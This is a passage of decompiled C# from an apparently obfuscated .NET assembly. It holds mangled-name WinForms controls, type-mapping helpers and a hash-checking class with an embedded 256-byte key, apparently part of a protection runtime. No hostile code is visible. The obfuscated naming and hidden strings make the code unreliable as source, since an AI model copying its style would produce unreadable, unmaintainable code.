	public readonly _000F_2005 _0003_2001_2000 = new _000F_2005(1243462194, 11);

	public readonly _000F_2005 _0005_2009_2000 = new _000F_2005(1424756587, 3);

	public readonly _000F_2005 _0003_2000 = new _000F_2005(-794530278, 11);

	public readonly _000F_2005 _0003_2002 = new _000F_2005(871507804, 2);

	public readonly _000F_2005 _0002_2002_2000 = new _000F_2005(1690888235, 11);

	public readonly _000F_2005 _0008_2003_2007 = new _000F_2005(-23284726, 11);

	public readonly _000F_2005 _0008_2000_2000 = new _000F_2005(338413809, 1);

	public readonly _000F_2005 _000F_2005 = new _000F_2005(-1663938134, 11);

	public readonly _000F_2005 _000E_2002_2000 = new _000F_2005(2043639948, 2);

	public readonly _000F_2005 _0005_2007 = new _000F_2005(1961753987, 2);

	public readonly _000F_2005 _000E_2003_2000 = new _000F_2005(1260395073, 11);

	public readonly _000F_2005 _0002_2006_2000 = new _000F_2005(-2089951312, 11);

	public readonly _000F_2005 _0005_200B = new _000F_2005(1416935688, 11);

	public readonly _000F_2005 _0003_2005_2000 = new _000F_2005(-1746893936, 11);

	public readonly _000F_2005 _0006_2003_2007 = new _000F_2005(1825439546, 11);

	public readonly _000F_2005 _0003_2004 = new _000F_2005(-2094479854, 11);

	public readonly _000F_2005 _0003_2003_2000 = new _000F_2005(75375303, 11);

	public readonly _000F_2005 _0006_2004_2007 = new _000F_2005(-616681090, 11);

	public readonly _000F_2005 _000F_2001 = new _000F_2005(-323471426, 11);

	public readonly _000F_2005 _0006_2006_2007 = new _000F_2005(1924411357, 11);

	public readonly _000F_2005 _000E_200A = new _000F_2005(1398151620, 11);

	public readonly _000F_2005 _0008_2008_2007 = new _000F_2005(-474235863, 11);

	public readonly _000F_2005 _0003_2005 = new _000F_2005(-2097318085, 11);

	public readonly _000F_2005 _000E_2005 = new _000F_2005(-1117822555, 11);

	public readonly _000F_2005 _000F_2007_2000 = new _000F_2005(17055666, 11);

	public readonly _000F_2005 _000F_2001_2007 = new _000F_2005(-524529810, 11);

	public readonly _000F_2005 _0006_2000_2000 = new _000F_2005(-229326003, 11);

	public readonly _000F_2005 _0006 = new _000F_2005(-680087915, 11);

	public readonly _000F_2005 _0003_200A = new _000F_2005(1196457833, 11);

	public readonly _000F_2005 _0002_2006_2007 = new _000F_2005(662192745, 11);

	public readonly _000F_2005 _0003_2008_2007 = new _000F_2005(686250905, 11);

	public readonly _000F_2005 _000E_2001 = new _000F_2005(340184996, 1);

	public readonly _000F_2005 _0005_2000_2000 = new _000F_2005(-1760911736, 11);

	public readonly _000F_2005 _0008_2006_2000 = new _000F_2005(1268705645, 1);

	public readonly _000F_2005 _0005_2007_2000 = new _000F_2005(-2008096407, 2);

	public readonly _000F_2005 _0003_200B = new _000F_2005(-728264188, 1);

	public readonly _000F_2005 _0008_2004_2007 = new _000F_2005(73770919, 11);

	public readonly _000F_2005 _0005_2008 = new _000F_2005(-746528615, 11);

	public readonly _000F_2005 _000F_2007 = new _000F_2005(-1363217592, 2);

	public readonly _000F_2005 _0006_2004 = new _000F_2005(-1814608493, 11);

	public readonly _000F_2005 _0005_2008_2000 = new _000F_2005(1467035566, 11);

	public readonly _000F_2005 _000F_2008_2000 = new _000F_2005(810588897, 11);

	public readonly _000F_2005 _0002_2004_2000 = new _000F_2005(-1049377174, 11);

	public readonly _000F_2005 _0003_2009_2000 = new _000F_2005(1433366338, 11);

	public readonly _000F_2005 _0008_2000 = new _000F_2005(928446229, 11);

	public readonly _000F_2005 _000E_2008 = new _000F_2005(1983700136, 11);

	public readonly _000F_2005 _000E_2005_2000 = new _000F_2005(-258719944, 11);

	public readonly _000F_2005 _0008_200B = new _000F_2005(418182427, 2);

	public readonly _000F_2005 _0002_2001_2007 = new _000F_2005(-503123182, 11);

	public readonly _000F_2005 _0008_2003 = new _000F_2005(-756690456, 2);

	public readonly _000F_2005 _000E_2000 = new _000F_2005(-406610889, 11);

	public readonly _000F_2005 _000F_2004 = new _000F_2005(1969427258, 11);

	public readonly _000F_2005 _0008_200A_2007 = new _000F_2005(-75365917, 11);

	public readonly _000F_2005 _0006_2008_2007 = new _000F_2005(86300111, 6);

	public readonly _000F_2005 _0008_200A = new _000F_2005(-1186136635, 12);

	public readonly _000F_2005 _0008_200B_2000 = new _000F_2005(-383445802, 12);

	public readonly _000F_2005 _0005_2004_2007 = new _000F_2005(-163065396, 11);

	public readonly _000F_2005 _0005_2003_2000 = new _000F_2005(843091523, 0);

	public readonly _000F_2005 _0005_200A_2000 = new _000F_2005(237862264, 11);

	public readonly _000F_2005 _0003_2002_2000 = new _000F_2005(-1652288084, 11);

	public readonly _000F_2005 _0006_2002_2000 = new _000F_2005(-378331283, 2);

	public readonly _000F_2005 _0008_2004_2000 = new _000F_2005(1781566493, 11);

	public readonly _000F_2005 _0002_2006 = new _000F_2005(-878933630, 2);

	public readonly _000F_2005 _0002_2003_2007 = new _000F_2005(271268766, 11);

	public readonly _000F_2005 _0005_2005_2000 = new _000F_2005(-1208530399, 11);

	public readonly _000F_2005 _0006_200A = new _000F_2005(-850317449, 11);

	public readonly _000F_2005 _0005_2006_2000 = new _000F_2005(246171754, 11);

	public readonly _000F_2005 _000E_2007 = new _000F_2005(1108289561, 1);

	public readonly _000F_2005 _0006_2006 = new _000F_2005(1355947146, 11);

	public bool _0008()
	{
		return _000E_200B_2000;
	}

	public void _0008(bool _0008)
	{
		_000E_200B_2000 = _0008;
	}
}
public sealed class _0003_0003 : Control
{
	public enum _0008
	{

	}

	private _0008 m__0008;

	private int _000E = 2;

	private Color _0006 = Color.Black;

	public _0003_0003()
	{
		DoubleBuffered = true;
	}

	public _0008 _0008()
	{
		return this.m__0008;
	}

	public void _0008(_0008 _0008)
	{
		this.m__0008 = _0008;
	}

	public int _0008()
	{
		return _000E;
	}

	public void _0008(int _0008)
	{
		_000E = _0008;
	}

	public Color _0008()
	{
		return _0006;
	}

	public void _0008(Color _0008)
	{
		_0006 = _0008;
	}

	protected override void OnPaint(PaintEventArgs _0008)
	{
		base.OnPaint(_0008);
		Pen pen = new Pen(this._0008(), this._0008());
		try
		{
			if (this._0008() == (_0008)0)
			{
				_0008.Graphics.DrawLine(pen, 0, base.Height / 2, base.Width, base.Height / 2);
			}
			else
			{
				_0008.Graphics.DrawLine(pen, base.Width / 2, 0, base.Width / 2, base.Height);
			}
		}
		finally
		{
			((IDisposable)pen).Dispose();
		}
	}

	protected override void OnLayout(LayoutEventArgs _0008)
	{
		base.OnLayout(_0008);
		if (this._0008() == (_0008)0)
		{
			base.Height = this._0008();
		}
		else
		{
			base.Width = this._0008();
		}
	}
}
public enum _0003_0010
{

}
public enum _0003_0016
{

}
internal sealed class _0003_2000
{
	private int m__0008;

	private bool _000E;

	public int _0008()
	{
		return this.m__0008;
	}

	public void _0008(int _0008)
	{
		this.m__0008 = _0008;
	}

	public bool _0008()
	{
		return _000E;
	}

	public void _0008(bool _0008)
	{
		_000E = _0008;
	}
}
internal abstract class _0003_2001 : _0005
{
	public _0003_2001(int _0008)
		: base(_0008)
	{
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		throw new InvalidOperationException();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		throw new InvalidOperationException();
	}
}
internal static class _0003_2002
{
	private static class _0008
	{
		public static readonly Dictionary<Type, int> _0008 = new Dictionary<Type, int>
		{
			{
				typeof(object),
				7
			},
			{
				typeof(byte),
				12
			},
			{
				typeof(sbyte),
				17
			},
			{
				typeof(short),
				26
			},
			{
				typeof(int),
				1
			},
			{
				typeof(long),
				13
			},
			{
				typeof(ushort),
				16
			},
			{
				typeof(uint),
				3
			},
			{
				typeof(ulong),
				14
			},
			{
				typeof(IntPtr),
				0
			},
			{
				typeof(UIntPtr),
				20
			},
			{
				typeof(float),
				22
			},
			{
				typeof(double),
				8
			},
			{
				typeof(bool),
				15
			},
			{
				typeof(char),
				6
			},
			{
				typeof(string),
				10
			}
		};
	}

	public static readonly Type _0008 = typeof(object);

	public static readonly Type _000E = typeof(ValueType);

	public static readonly Type _0006 = typeof(Enum);

	public static readonly Type _0003 = typeof(Nullable<>);

	public static readonly Type _0002 = typeof(void);

	public static readonly Assembly _0005 = typeof(_0003_2002).Assembly;

	public static bool _0008(Type _0008)
	{
		if (_0008.IsGenericType && !_0008.IsGenericTypeDefinition)
		{
			return _0008.GetGenericTypeDefinition() == _0003;
		}
		return false;
	}

	public static Type _0008(Type _0008)
	{
		while (_0008.HasElementType)
		{
			_0008 = _0008.GetElementType();
		}
		return _0008;
	}

	public static Type _000E(Type _0008)
	{
		if (_0008.HasElementType && !_0008.IsArray)
		{
			_0008 = _0008.GetElementType();
		}
		return _0008;
	}

	public static Stack<_0006_2002> _0008(Type _0008)
	{
		Stack<_0006_2002> stack = new Stack<_0006_2002>();
		Type type = _0008;
		while (true)
		{
			if (type.IsArray)
			{
				stack.Push(new _0006_2002
				{
					_0008 = 2,
					_000E = type.GetArrayRank()
				});
			}
			else if (type.IsByRef)
			{
				stack.Push(new _0006_2002
				{
					_0008 = 1
				});
			}
			else
			{
				if (!type.IsPointer)
				{
					break;
				}
				stack.Push(new _0006_2002
				{
					_0008 = 0
				});
			}
			type = type.GetElementType();
		}
		return stack;
	}

	public static Stack<_0006_2002> _0008(string _0008)
	{
		string text = _0008;
		Stack<_0006_2002> stack = new Stack<_0006_2002>();
		while (true)
		{
			if (text.EndsWith(_0006_001A._0008(588426056), StringComparison.Ordinal))
			{
				stack.Push(new _0006_2002
				{
					_0008 = 1
				});
				text = text.Substring(0, text.Length - 1);
				continue;
			}
			if (text.EndsWith(_0006_001A._0008(588426064), StringComparison.Ordinal))
			{
				stack.Push(new _0006_2002
				{
					_0008 = 0
				});
				text = text.Substring(0, text.Length - 1);
				continue;
			}
			if (text.EndsWith(_0006_001A._0008(588426072), StringComparison.Ordinal))
			{
				stack.Push(new _0006_2002
				{
					_0008 = 2,
					_000E = 1
				});
				text = text.Substring(0, text.Length - 2);
				continue;
			}
			if (!text.EndsWith(_0006_001A._0008(588426095), StringComparison.Ordinal))
			{
				break;
			}
			int num = 1;
			int num2 = -1;
			for (int num3 = text.Length - 2; num3 >= 0; num3--)
			{
				switch (text[num3])
				{
				case ',':
					num++;
					break;
				case '[':
					num2 = num3;
					num3 = -1;
					break;
				default:
					throw new InvalidOperationException(_0006_001A._0008(588426102));
				}
			}
			if (num2 < 0)
			{
				throw new InvalidOperationException(_0006_001A._0008(588426104));
			}
			text = text.Substring(0, num2);
			stack.Push(new _0006_2002
			{
				_0008 = 2,
				_000E = num
			});
		}
		return stack;
	}

	public static Type _0008(Type _0008, Stack<_0006_2002> _000E)
	{
		Type type = _0008;
		while (_000E.Count > 0)
		{
			_0006_2002 obj = _000E.Pop();
			switch (obj._0008)
			{
			case 2:
				type = ((obj._000E != 1) ? type.MakeArrayType(obj._000E) : type.MakeArrayType());
				break;
			case 1:
				type = type.MakeByRefType();
				break;
			case 0:
				type = type.MakePointerType();
				break;
			}
		}
		return type;
	}

	public static int _0008(Type _0008)
	{
		if (_0003_2002._0008._0008.TryGetValue(_0008, out var value))
		{
			return value;
		}
		if (_0008.IsArray)
		{
			return 9;
		}
		if (_0008.IsValueType)
		{
			if (_0008.IsSubclassOf(_0006))
			{
				return 19;
			}
			if (_0003_2002._0008(_0008))
			{
				return 5;
			}
			return 25;
		}
		return 4;
	}
}
internal sealed class _0003_2003 : _0003_200A, IDisposable
{
	private List<byte> m__0008 = new List<byte>();

	[SpecialName]
	public int _0003_200A_2008_2006_2000_0008()
	{
		return this.m__0008.Count;
	}

	public void _0003_200A_2008_2006_2000_0008()
	{
		this.m__0008.Clear();
	}

	public _0003_200A _0003_200A_2008_2006_2000_0008()
	{
		return new _0003_2003();
	}

	public void Dispose()
	{
		this._0003_200A_2008_2006_2000_0008();
		this.m__0008 = null;
	}

	public void _0003_200A_2008_2006_2000_0008(int _0008, out byte _000E)
	{
		_000E = this._0008(this.m__0008[_0008], _0008);
	}

	public void _0003_200A_2008_2006_2000_000E(int _0008, ref byte _000E)
	{
		int num = this.m__0008.Count;
		while (true)
		{
			if (num > _0008)
			{
				this.m__0008[_0008] = this._000E(_000E, _0008);
				return;
			}
			if (num == _0008)
			{
				break;
			}
			this.m__0008.Add(this._000E(0, num));
			num++;
		}
		this.m__0008.Add(this._000E(_000E, num));
	}

	private byte _0008(byte _0008, int _000E)
	{
		throw new NotImplementedException();
	}

	private byte _000E(byte _0008, int _000E)
	{
		throw new NotImplementedException();
	}
}
internal interface _0003_2004
{
	int _0003_2004_2008_2006_2000_0008();

	int _0003_2004_2008_2006_2000_000E();

	int _0003_2004_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006, byte[] _0003, int _0002, RandomNumberGenerator _0005);
}
internal sealed class _0003_2005 : _0003_2004, IDisposable
{
	private sealed class _0008
	{
		public bool _0008;

		public _0003_2004 _000E;
	}

	private readonly _0002_2009 m__0008;

	private readonly bool m__000E;

	private readonly bool _0006;

	private readonly int _0003;

	private readonly int _0002;

	private _0008 _0005;

	private bool _000F;

	private readonly object _0008_2001 = new object();

	public _0003_2005(bool _0008, _0002_2009 _000E, bool _0006 = false)
	{
		this.m__000E = _0008;
		this.m__0008 = _000E;
		this._0006 = _0006;
		this._0006 = true;
		int num = _000E._0008()._0008();
		_0003 = _0003_2005._0008(num, _0008);
		_0002 = _0003_2005._000E(num, _0008);
	}

	public bool _0008()
	{
		return this.m__000E;
	}

	[SpecialName]
	[CompilerGenerated]
	public int _0003_2004_2008_2006_2000_0008()
	{
		return _0003;
	}

	[SpecialName]
	[CompilerGenerated]
	public int _0003_2004_2008_2006_2000_000E()
	{
		return _0002;
	}

	private static int _0008(int _0008, bool _000E)
	{
		if (!_000E)
		{
			return (_0008 + 7) / 8;
		}
		return (_0008 - 1) / 8;
	}

	private static int _000E(int _0008, bool _000E)
	{
		if (!_000E)
		{
			return (_0008 - 1) / 8;
		}
		return (_0008 + 7) / 8;
	}

	public int _0003_2004_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006, byte[] _0003, int _0002, RandomNumberGenerator _0005)
	{
		this._000E();
		_0008 obj = this._0005;
		try
		{
			return obj._000E._0003_2004_2008_2006_2000_0008(_0008, _000E, _0006, _0003, _0002, _0005);
		}
		catch when (obj._0008)
		{
			this._0008();
			obj = this._0005;
			return obj._000E._0003_2004_2008_2006_2000_0008(_0008, _000E, _0006, _0003, _0002, _0005);
		}
	}

	private void _0008()
	{
		lock (_0008_2001)
		{
			_0008 obj = _0005;
			if (!obj._0008)
			{
				return;
			}
			try
			{
				if (obj._000E is IDisposable disposable)
				{
					disposable.Dispose();
				}
			}
			catch
			{
			}
			_0003_2004 obj3 = _0003_2005_2008_2006_2000_0008(this.m__000E, this.m__0008);
			if (obj3 == null)
			{
				throw new InvalidOperationException();
			}
			_0005 = new _0008
			{
				_0008 = false,
				_000E = obj3
			};
		}
	}

	private void _000E()
	{
		if (_000F)
		{
			return;
		}
		lock (_0008_2001)
		{
			if (_000F)
			{
				return;
			}
			_0003_2004 obj;
			if (!_0006 && (obj = _0003_2005_2008_2006_2000_000E(this.m__000E, this.m__0008)) != null)
			{
				_0005 = new _0008
				{
					_0008 = true,
					_000E = obj
				};
			}
			else
			{
				obj = _0003_2005_2008_2006_2000_0008(this.m__000E, this.m__0008);
				if (obj == null)
				{
					throw new InvalidOperationException();
				}
				_0005 = new _0008
				{
					_0008 = false,
					_000E = obj
				};
			}
			_000F = true;
		}
	}

	protected virtual _0003_2004 _0003_2005_2008_2006_2000_0008(bool _0008, _0002_2009 _000E)
	{
		return new _0002_2004(_0008, _000E);
	}

	protected virtual _0003_2004 _0003_2005_2008_2006_2000_000E(bool _0008, _0002_2009 _000E)
	{
		return _0008_2008._0008(_0008, _000E);
	}

	public void Dispose()
	{
		if (_0005?._000E is IDisposable disposable)
		{
			disposable.Dispose();
			_0005 = null;
		}
	}
}
internal sealed class _0003_2006 : _0005
{
	private new UIntPtr m__0008;

	public _0003_2006()
		: base(20)
	{
	}

	public new UIntPtr _0008()
	{
		return this.m__0008;
	}

	public void _0008(UIntPtr _0008)
	{
		this.m__0008 = _0008;
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0003_2006 obj = new _0003_2006();
		obj._0008(this.m__0008);
		obj._0008(base._0008());
		return obj;
	}

	[SpecialName]
	public override object _0005_2008_2006_2000_0008()
	{
		return _0008();
	}

	[SpecialName]
	public override void _0005_2008_2006_2000_0008(object _0008)
	{
		this._0008((UIntPtr)_0008);
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		switch (_0008._0008())
		{
		case 20:
			this._0008(((_0003_2006)_0008)._0008());
			break;
		case 12:
			this._0008((UIntPtr)((_0002_2001_2000)_0008)._0008());
			break;
		case 1:
			this._0008((UIntPtr)(ulong)((_000F)_0008)._0008());
			break;
		case 16:
			this._0008((UIntPtr)((_0008_2006)_0008)._0008());
			break;
		case 3:
			this._0008((UIntPtr)((_000F_2008)_0008)._0008());
			break;
		case 13:
			this._0008((UIntPtr)(ulong)((_000E_2009)_0008)._0008());
			break;
		case 14:
			this._0008((UIntPtr)((_0006_200B)_0008)._0008());
			break;
		case 7:
			this._0008((UIntPtr)((_0008_200A)_0008)._0008());
			break;
		case 22:
			this._0008((UIntPtr)(ulong)((_000F_2007)_0008)._0008());
			break;
		case 19:
			this._0008(new UIntPtr(Convert.ToUInt64(((_0008_0003)_0008)._0008())));
			break;
		case 8:
			this._0008((UIntPtr)(ulong)((_0005_2009)_0008)._0008());
			break;
		default:
			throw new ArgumentOutOfRangeException();
		}
		return this;
	}
}
internal abstract class _0003_2007 : _0003_2001
{
	private new Type m__0008;

	public _0003_2007(int _0008)
		: base(_0008)
	{
	}

	public new Type _0008()
	{
		return this.m__0008;
	}

	public new void _0008(Type _0008)
	{
		this.m__0008 = _0008;
	}

	public abstract object _0003_2007_2008_2006_2000_0008();

	public abstract void _0003_2007_2008_2006_2000_0008(object _0008);

	public abstract bool _0003_2007_2008_2006_2000_0008(_0003_2007 _0008);
}
internal sealed class _0003_2008
{
	public byte[] _0008;

	public int _000E;

	public int _0006;

	public DateTime _0003 = DateTime.UtcNow.AddTicks(1L);
}
internal sealed class _0003_2009 : _0008_2004
{
	private int m__0008;

	private int m__000E;

	public int _0008()
	{
		return this.m__0008;
	}

	public void _0008(int _0008)
	{
		this.m__0008 = _0008;
	}

	public int _000E()
	{
		return this.m__000E;
	}

	public void _000E(int _0008)
	{
		this.m__000E = _0008;
	}

	[SpecialName]
	public override byte _0008_2004_2008_2006_2000_0008()
	{
		return 3;
	}
}
internal interface _0003_200A : IDisposable
{
	int _0003_200A_2008_2006_2000_0008();

	void _0003_200A_2008_2006_2000_0008(int _0008, out byte _000E);

	void _0003_200A_2008_2006_2000_000E(int _0008, ref byte _000E);

	void _0003_200A_2008_2006_2000_0008();

	_0003_200A _0003_200A_2008_2006_2000_0008();
}
internal static class _0003_200B
{
	[StructLayout(LayoutKind.Explicit, Pack = 1, Size = 256)]
	private struct a1
	{
	}

	private static readonly _0005_200B m__0008 = _0005_200B._000E(65537uL);

	private static readonly byte[] _000E = _0008();

	private static _0003_2005 _0006;

	private static readonly object _0003 = new object();

	private static bool _0002;

	internal static a1 a1/* Not supported: data(C3 29 17 5C A7 9F 31 E8 DF FE 5F 50 FD 5C 32 3F 84 FD D7 45 86 4E 36 7E 4D 99 2D D4 AE C8 CF 4C EA D7 09 28 C7 3B B2 88 28 EC 4C F0 3D 21 DB 4B 72 F7 34 06 0C 1A FB 17 C0 03 33 4E 6B 41 AB 10 78 2D 86 CB 5A BE 82 49 52 B4 17 7A 3D 6F EF 93 19 CC DE B5 7C B1 67 1B 20 67 A4 1B A6 09 6F BB 9C B7 77 7E E4 AD 0B 9D F1 F5 C4 16 9F B0 90 79 C6 85 30 BC 01 77 2E B5 57 FC AB 63 F9 7F 92 9B 37 69 27 4D 4C AF 7B 1A 7E 05 91 2E C3 0B 3D F5 19 2E 33 CE 82 9B 84 62 6A 7B 50 19 70 CC 19 87 0F 5A 1B E6 2B B5 8A 98 8E 71 B5 E6 2A E2 29 E3 ED EA F7 14 27 D0 D6 13 1C 3C DC 98 0C 1D 40 40 64 BE F2 01 C8 53 EB 51 2C 22 28 31 FB 78 9C 9E D8 E9 C5 53 B5 DE 8F 48 39 6B CD A8 59 57 B1 A4 BD 7C 78 56 36 B6 A6 61 BE DC 23 D9 B0 D0 32 55 DD F9 F4 BA AB AD 23 16 44 7A 33 39 56 AA 67 0D) */;

	private static void _0008()
	{
		if (_0002)
		{
			return;
		}
		lock (_0003)
		{
			if (!_0002)
			{
				_0005_200B obj = new _0005_200B(1, _000E);
				_0002_2009 obj2 = new _0002_2009(_0008: false, obj, _0003_200B.m__0008);
				_0006 = new _0003_2005(_0008: true, obj2);
				_0002 = true;
			}
		}
	}

	private static byte[] _0008()
	{
		return new byte[256]
		{
			195, 41, 23, 92, 167, 159, 49, 232, 223, 254,
			95, 80, 253, 92, 50, 63, 132, 253, 215, 69,
			134, 78, 54, 126, 77, 153, 45, 212, 174, 200,
			207, 76, 234, 215, 9, 40, 199, 59, 178, 136,
			40, 236, 76, 240, 61, 33, 219, 75, 114, 247,
			52, 6, 12, 26, 251, 23, 192, 3, 51, 78,
			107, 65, 171, 16, 120, 45, 134, 203, 90, 190,
			130, 73, 82, 180, 23, 122, 61, 111, 239, 147,
			25, 204, 222, 181, 124, 177, 103, 27, 32, 103,
			164, 27, 166, 9, 111, 187, 156, 183, 119, 126,
			228, 173, 11, 157, 241, 245, 196, 22, 159, 176,
			144, 121, 198, 133, 48, 188, 1, 119, 46, 181,
			87, 252, 171, 99, 249, 127, 146, 155, 55, 105,
			39, 77, 76, 175, 123, 26, 126, 5, 145, 46,
			195, 11, 61, 245, 25, 46, 51, 206, 130, 155,
			132, 98, 106, 123, 80, 25, 112, 204, 25, 135,
			15, 90, 27, 230, 43, 181, 138, 152, 142, 113,
			181, 230, 42, 226, 41, 227, 237, 234, 247, 20,
			39, 208, 214, 19, 28, 60, 220, 152, 12, 29,
			64, 64, 100, 190, 242, 1, 200, 83, 235, 81,
			44, 34, 40, 49, 251, 120, 156, 158, 216, 233,
			197, 83, 181, 222, 143, 72, 57, 107, 205, 168,
			89, 87, 177, 164, 189, 124, 120, 86, 54, 182,
			166, 97, 190, 220, 35, 217, 176, 208, 50, 85,
			221, 249, 244, 186, 171, 173, 35, 22, 68, 122,
			51, 57, 86, 170, 103, 13
		};
	}

	public static bool _0008(object _0008, byte[] _000E, ulong _0006, int _0003)
	{
		if (_000E == null)
		{
			return false;
		}
		if (_0003_200B._0008(_0008))
		{
			return _0003 switch
			{
				1 => throw new ArgumentNullException(_0006_001A._0008(588426021)), 
				2 => throw new NullReferenceException(_0006_001A._0008(588426021)), 
				0 => false, 
				_ => throw new ArgumentOutOfRangeException(_0006_001A._0008(588426025)), 
			};
		}
		_0003_200B._0008();
		byte[] array = _0008_2009._0008(_0008, _0006, _0003_200B._0006, null);
		return _0003_200B._0008(_000E, array);
	}

	private static bool _0008(byte[] _0008, byte[] _000E)
	{
		if (_0008.Length != _000E.Length)
		{
			return false;
		}
		for (int i = 0; i < _0008.Length; i++)
		{
			if (_0008[i] != _000E[i])
			{
				return false;
			}
		}
		return true;
	}

	public static byte[] _0008(object[] _0008, byte[] _000E, ulong _0006)
	{
		if (_0008 == null)
		{
			throw new ArgumentNullException(_0006_001A._0008(588426178));
		}
		if (_000E == null)
		{
			throw new ArgumentNullException(_0006_001A._0008(588426199));
		}
		byte[] array2;
		using (MemoryStream memoryStream = new MemoryStream())
		{
			for (int i = 0; i < _0008.Length; i++)
			{
				byte[] array = _0008_2009._0008(_0008[i]);
				memoryStream.Write(array, 0, array.Length);
			}
			array2 = memoryStream.ToArray();
		}
		return new _0006_200A(array2, (long)_0006)._0008(_000E);
	}

	internal static bool _0008(object _0008)
	{
		if (_0008 == null)
		{
			return true;
		}
		if (!(_0008 is string) && _0008 is IEnumerable enumerable)
		{
			foreach (object item in enumerable)
			{
				if (_0003_200B._0008(item))
				{
					return true;
				}
			}
		}
		return false;
	}
}
public sealed class _0005_0003 : Control
{
	public enum _0008
	{

	}

	private float m__0008 = 5f;

	private float m__000E = 5f;

	private float m__0006 = 55f;

	private float m__0003;

	private Color m__0002 = Color.FromArgb(15, 16, 17);

	private Color m__0005 = Color.FromArgb(15, 16, 17);

	private Color _000F = Color.FromArgb(120, 135, 155);

	private float _0008_2001 = 0.3f;

	private float _000E_2001 = 0.02f;

	private int _0006_2001 = 5;

	private Color _0003_2001 = Color.FromArgb(110, 130, 150);

	private _0008 _0002_2001;

	private readonly System.Windows.Forms.Timer _0005_2001 = new System.Windows.Forms.Timer();

	private float _000F_2001;

	public _0005_0003()
	{
		SetStyle(ControlStyles.UserPaint | ControlStyles.ResizeRedraw | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
		DoubleBuffered = true;
		_0005_2001.Interval = 16;
		_0005_2001.Tick += _0008;
		_0005_2001.Start();
		BackColor = this._0008();
	}

	public float _0008()
	{
		return this.m__0008;
	}

	public void _0008(float _0008)
	{
		this.m__0008 = _0008;
	}

	public float _000E()
	{
		return this.m__000E;
	}

	public void _000E(float _0008)
	{
		this.m__000E = _0008;
	}

	public float _0006()
	{
		return this.m__0006;
	}

	public void _0006(float _0008)
	{
		this.m__0006 = _0008;
	}

	public float _0003()
	{
		return this.m__0003;
	}

	public void _0003(float _0008)
	{
		this.m__0003 = _0008;
	}

	public int _0008()
	{
		return _0005_2001.Interval;
	}

	public void _0008(int _0008)
	{
		_0005_2001.Interval = Math.Max(1, _0008);
	}

	public Color _0008()
	{
		return this.m__0002;
	}

	public void _0008(Color _0008)
	{
		this.m__0002 = _0008;
	}

	public Color _000E()
	{
		return this.m__0005;
	}

	public void _000E(Color _0008)
	{
		this.m__0005 = _0008;
	}

	public Color _0006()
	{
		return _000F;
	}

	public void _0006(Color _0008)
	{
		_000F = _0008;
	}

	public float _0002()
	{
		return _0008_2001;
	}

	public void _0002(float _0008)
	{
		_0008_2001 = _0008;
	}

	public float _0005()
	{
		return _000E_2001;
	}

	public void _0005(float _0008)
	{
		_000E_2001 = _0008;
	}

	public int _000E()
	{
		return _0006_2001;
	}

	public void _000E(int _0008)
	{
		_0006_2001 = _0008;
	}

	public Color _0003()
	{
		return _0003_2001;
	}

	public void _0003(Color _0008)
	{
		_0003_2001 = _0008;
	}

	public _0008 _0008()
	{
		return _0002_2001;
	}

	public void _0008(_0008 _0008)
	{
		_0002_2001 = _0008;
	}

	protected override void Dispose(bool _0008)
	{
		if (_0008)
		{
			_0005_2001.Stop();
			_0005_2001.Dispose();
		}
		base.Dispose(_0008);
	}

	private void _0008(object _0008, EventArgs _000E)
	{
		_000F_2001 += _0002();
		float num = this._0008();
		if (this._0003() > 0f)
		{
			num = Math.Max(this._000E(), Math.Min(this._0006(), this._0008()));
		}
		this._0008(num);
		Invalidate();
	}

	protected override void OnPaint(PaintEventArgs _0008)
	{
		Graphics graphics = _0008.Graphics;
		graphics.SmoothingMode = SmoothingMode.AntiAlias;
		Rectangle clientRectangle = base.ClientRectangle;
		LinearGradientBrush linearGradientBrush = new LinearGradientBrush(clientRectangle, this._0008(), this._000E(), LinearGradientMode.Vertical);
		try
		{
			graphics.FillRectangle(linearGradientBrush, clientRectangle);
		}
		finally
		{
			((IDisposable)linearGradientBrush).Dispose();
		}
		if (clientRectangle.Width <= 0 || clientRectangle.Height <= 0)
		{
			return;
		}
		int num = clientRectangle.Width;
		int num2 = clientRectangle.Height;
		float num3 = Math.Max(this._000E(), Math.Min(this._0006(), this._0008()));
		if (num3 <= 0f)
		{
			return;
		}
		PointF[] array = new PointF[num];
		for (int i = 0; i < num; i++)
		{
			float num4 = (float)i * _0005() + _000F_2001;
			float num5 = (float)num2 / 2f + (float)Math.Sin(num4) * num3;
			array[i] = new PointF(i, num5);
		}
		Pen pen = new Pen(this._0006(), 1.6f);
		try
		{
			pen.LineJoin = LineJoin.Round;
			graphics.DrawLines(pen, array);
		}
		finally
		{
			((IDisposable)pen).Dispose();
		}
	}
}
internal sealed class _0005_0010 : Control
{
	[StructLayout(LayoutKind.Auto)]
	private struct _0002 : IAsyncStateMachine
	{
		public int _0008;

		public AsyncVoidMethodBuilder _000E;

		public _0005_0010 _0006;

		private TaskAwaiter _0003;

		private void MoveNext()
		{
			int num = _0008;
			_0005_0010 obj = _0006;
			try
			{
				if (num == 0)
				{
					goto IL_005e;
				}
				_000E obj2 = new _000E();
				if (obj._000E_2004 != (_0005)1 && obj._000E_2004 != (_0005)3)
				{
					obj._000E_2004 = (_0005)1;
					obj._000E_2006 = (obj._0006_2006 = 0f);
					obj._0003();
					obj2._0008 = obj.m__000E_2001;
					goto IL_005e;
				}
				goto end_IL_000e;
				IL_005e:
				try
				{
					TaskAwaiter awaiter;
					if (num != 0)
					{
						awaiter = Task.Run((Action)obj2._0008).GetAwaiter();
						if (!awaiter.IsCompleted)
						{
							num = (_0008 = 0);
							_0003 = awaiter;
							_000E.AwaitUnsafeOnCompleted(ref awaiter, ref this);
							return;
						}
					}
					else
					{
						awaiter = _0003;
						_0003 = default(TaskAwaiter);
						num = (_0008 = -1);
					}
					awaiter.GetResult();
				}
				catch (Exception)
				{
				}
				if (!obj.IsDisposed)
				{
					obj._000E_2004 = (_0005)2;
					obj._0003();
				}
				end_IL_000e:;
			}
			catch (Exception exception)
			{
				_0008 = -2;
				_000E.SetException(exception);
				return;
			}
			_0008 = -2;
			_000E.SetResult();
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

